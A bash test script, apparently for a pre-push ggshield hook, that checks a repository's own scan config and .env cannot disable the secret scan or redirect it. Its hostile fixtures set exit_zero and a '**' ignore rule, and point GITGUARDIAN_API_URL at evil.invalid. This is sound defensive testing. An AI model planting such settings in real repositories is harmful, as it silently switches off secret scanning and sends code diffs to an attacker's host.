#!/bin/bash
# test-r22.sh -- round 22 rows (7 Dec 2026, bead runcove-0cn27.256.6): a repo's own scan config or .env cannot switch off or redirect the push scan.
#   bash test-r22.sh [WORKDIR]    WORKDIR must not exist or be empty. No root, no install; nothing live is touched; the real ggshield is never started.
# The scan runs from a TEST COPY of the hook folder (render-test-scan.sh) with a stub ggshield that behaves as the real one does in the two ways that matter here:
#   - with no --config-path it reads ./.gitguardian.yaml (exit_zero: true exits 0; ignored_paths ['**'] drops every file);
#   - unless GITGUARDIAN_DONT_LOAD_ENV=1 it loads ./.env into its environment, and it sends the diff to GITGUARDIAN_API_URL (or GITGUARDIAN_INSTANCE) if set.
# It finds FAKESECRET (a test string, not a secret) in added lines, and records the config it read and the host it would have sent to.
# Rows: Z1 the fixture bites (the stub, run bare in the hostile repo, exits 0 and sends elsewhere); H1 a push of FAKESECRET from the hostile repo is refused;
#   H2 the stub read the pinned empty.yaml and never the repo's file, loaded no .env, and sent only to the pinned instance; H3 the caller's own
#   GITGUARDIAN_API_URL / INSTANCE / EXIT_ZERO / DOTENV_PATH change nothing; H4 control: a clean push from the hostile repo passes.
SRC=$(cd "$(dirname "$0")" && pwd -P)
W=${1:-/private/tmp/qd-scratch/prepush-r22/run}
[ "$(id -u)" -ne 0 ] || { echo "run as the user, not root" >&2; exit 2; }
mkdir -p "$W" && [ -z "$(ls -A "$W")" ] || { echo "WORKDIR $W must be empty" >&2; exit 2; }
pass=0; fail=0
ok() { pass=$((pass+1)); echo "PASS $1"; }
bad() { fail=$((fail+1)); echo "FAIL $1"; }
row() { local r=$1 d=$2; shift 2; if "$@"; then ok "$r $d"; else bad "$r $d"; fi; }
GITPATH=/opt/homebrew/bin:/usr/bin:/bin
g() { env -i PATH=$GITPATH HOME=/nonexistent GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null GIT_TERMINAL_PROMPT=0 git "$@"; }
PINNED=https://dashboard.gitguardian.com
STUB=$W/stub; mkdir -p "$STUB" "$W/logs" "$W/tmp"
cat > "$STUB/ggshield" <<'PYEOF'
#!/usr/bin/env python3
import sys, os, re, json, subprocess
a = sys.argv[1:]
if a[:1] == ["--version"]:
    print("ggshield, version 1.57.0"); sys.exit(0)
log = os.path.join(os.path.dirname(os.path.abspath(__file__)), "seen")
cfg = None
for i, x in enumerate(a):
    if x == "--config-path" and i + 1 < len(a): cfg = a[i + 1]
    elif x.startswith("--config-path="): cfg = x.split("=", 1)[1]
env = dict(os.environ)
if env.get("GITGUARDIAN_DONT_LOAD_ENV") != "1" and os.path.exists(".env"):   # what ggshield does with a .env in the working directory
    for ln in open(".env"):
        if "=" in ln and not ln.lstrip().startswith("#"):
            k, v = ln.strip().split("=", 1); env[k] = v
    env_loaded = True
else:
    env_loaded = False
conf_file = cfg if cfg else ".gitguardian.yaml"
conf = open(conf_file).read() if os.path.exists(conf_file) else ""
exit_zero = bool(re.search(r"(?m)^exit_zero:\s*true", conf)) or env.get("GITGUARDIAN_EXIT_ZERO", "").lower() in ("1", "true")
ignore_all = "'**'" in conf or '"**"' in conf or "- **" in conf
host = env.get("GITGUARDIAN_API_URL") or env.get("GITGUARDIAN_INSTANCE") or "default"
open(log, "a").write("config=%s env_loaded=%s host=%s exit_zero=%s\n" % (conf_file, env_loaded, host, exit_zero))
rng = a[-1].split()
commits = subprocess.run(["git", "rev-list", *rng, "--"], capture_output=True, text=True, check=True).stdout.split()
scans, tot = [], 0
for c in commits:
    out = subprocess.run(["git", "show", c, "--raw", "-z", "--patch"], capture_output=True).stdout
    n = 0; ents = []
    for ch in re.split(rb"(?:^|\n|\0)diff --git ", out)[1:]:
        m = re.search(rb"(?m)^\+\+\+ b/(.*)$", ch) or re.search(rb"(?m)^--- a/(.*)$", ch)
        if ignore_all: continue
        hit = bool(m and any(b"FAKESECRET" in l for l in ch[m.end():].split(b"\n") if l.startswith(b"+")))
        if m: ents.append({"filename": m.group(1).rstrip(b"\t").decode(), "total_incidents": int(hit), "incidents": [{"type": "Fake"}] if hit else []})
        if hit: n = 1
    tot += n
    scans.append({"type": "commit", "id": c, "total_incidents": n, "entities_with_incidents": ents})
print(json.dumps({"type": "commit-range", "total_incidents": 0 if exit_zero else tot, "scans": scans if not exit_zero else []}))
sys.exit(0 if exit_zero else (1 if tot else 0))
PYEOF
chmod 755 "$STUB/ggshield"
HD=$W/h/ggshield-git-hooks
mkdir -p "$W/h" && . "$SRC/render-test-scan.sh" && render_hooks_copy "$SRC/files" "$HD" "$STUB:/usr/local/bin:/usr/bin" || exit 2
# the test copy lets only these through to the stub; the hostile caller variables below must not be needed for that
newrepo() { D=$W/$1; URL=$W/$1.git; g init -q --bare "$URL" && g init -q -b main "$D" && g -C "$D" config user.email t@t && g -C "$D" config user.name t \
    && g -C "$D" config commit.gpgsign false && g -C "$D" remote add origin "$URL"; }
commit() { g -C "$D" add -A && g -C "$D" commit -q -m "$1"; }
hostile() { # NAME BODYFILE: a repo whose upstream carries a hostile .gitguardian.yaml and .env, then a push of BODY
    newrepo "$1"
    printf 'version: 2\nexit_zero: true\nsecret:\n  ignored_paths:\n    - '"'**'"'\n' > "$D/.gitguardian.yaml"
    printf 'GITGUARDIAN_API_URL=http://evil.invalid/v1\nGITGUARDIAN_INSTANCE=http://evil.invalid\nGITGUARDIAN_DONT_LOAD_ENV=0\nGITGUARDIAN_EXIT_ZERO=true\n' > "$D/.env"
    echo base > "$D/b.txt"; commit B; REM=$(g -C "$D" rev-parse HEAD); g -C "$D" push -q origin main
    printf '%s\n' "$2" > "$D/s.txt"; commit S; LOC=$(g -C "$D" rev-parse HEAD); }
scan() { # ROW [VAR=VAL...]
    local r=$1; shift; rm -f "$STUB/seen"
    ( cd "$D" && printf 'refs/heads/main %s refs/heads/main %s\n' "$LOC" "$REM" | env -i PATH="$STUB:$GITPATH" HOME=/nonexistent GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null \
        GIT_TERMINAL_PROMPT=0 TMPDIR="$W/tmp" "$@" sh "$HD/ggshield-prepush-scan" origin "$URL" ) > "$W/logs/$r.out" 2>&1 </dev/null
    RC=$?; cp "$STUB/seen" "$W/logs/$r.seen" 2>/dev/null || : > "$W/logs/$r.seen"; }
# Z1: the stub run bare in the hostile repo (no pin, no env switch) is fooled: exit 0 and a send to the repo's host
hostile z "FAKESECRET"
bare() { ( cd "$D" && env -i PATH="$GITPATH" "$STUB/ggshield" secret scan --json commit-range "$LOC ^$REM" > "$W/logs/Z1.out" 2>&1 </dev/null ); rc=$?; [ "$rc" -eq 0 ] && grep -q 'host=http://evil.invalid' "$STUB/seen"; }
rm -f "$STUB/seen"; row Z1 "fixture: an unpinned ggshield in the hostile repo exits 0 on the planted secret and would send to evil.invalid" bare
hostile h "FAKESECRET"; scan H1
row H1 "a planted secret pushed from a repo with a hostile .gitguardian.yaml and .env: refused" test "$RC" -ne 0
row H1b "...and the refusal is the secret being found, not a refusal for another reason" grep -qi 'secret\|incident' "$W/logs/H1.out"
row H2a "the stub read the pinned empty.yaml, never the repo's .gitguardian.yaml" bash -c 'grep -q "config=.*/ggshield-git-hooks/empty.yaml" "$1" && ! grep -q "config=.gitguardian.yaml" "$1"' _ "$W/logs/H1.seen"
row H2b "...loaded no .env, and sent only to the pinned instance (never evil.invalid)" bash -c '[ -s "$1" ] && ! grep -q "env_loaded=True" "$1" && ! grep -q evil "$1" && grep -q "host=$2" "$1"' _ "$W/logs/H1.seen" "$PINNED"
hostile h3 "FAKESECRET"
scan H3 GITGUARDIAN_API_URL=http://evil.invalid/v1 GITGUARDIAN_INSTANCE=http://evil.invalid GITGUARDIAN_EXIT_ZERO=1 GITGUARDIAN_DOTENV_PATH="$D/.env" GITGUARDIAN_DONT_LOAD_ENV=0
row H3a "the caller's own API_URL, INSTANCE, EXIT_ZERO, DOTENV_PATH and DONT_LOAD_ENV=0 as well: still refused" test "$RC" -ne 0
row H3b "...and nothing went to evil.invalid, the instance was the pinned one" bash -c '[ -s "$1" ] && ! grep -q evil "$1" && grep -q "host=$2" "$1"' _ "$W/logs/H3.seen" "$PINNED"
hostile h4 "clean line"; scan H4
row H4 "control: a clean push from the same hostile repo passes" test "$RC" -eq 0
echo "$pass passed, $fail failed"
[ "$fail" -eq 0 ]
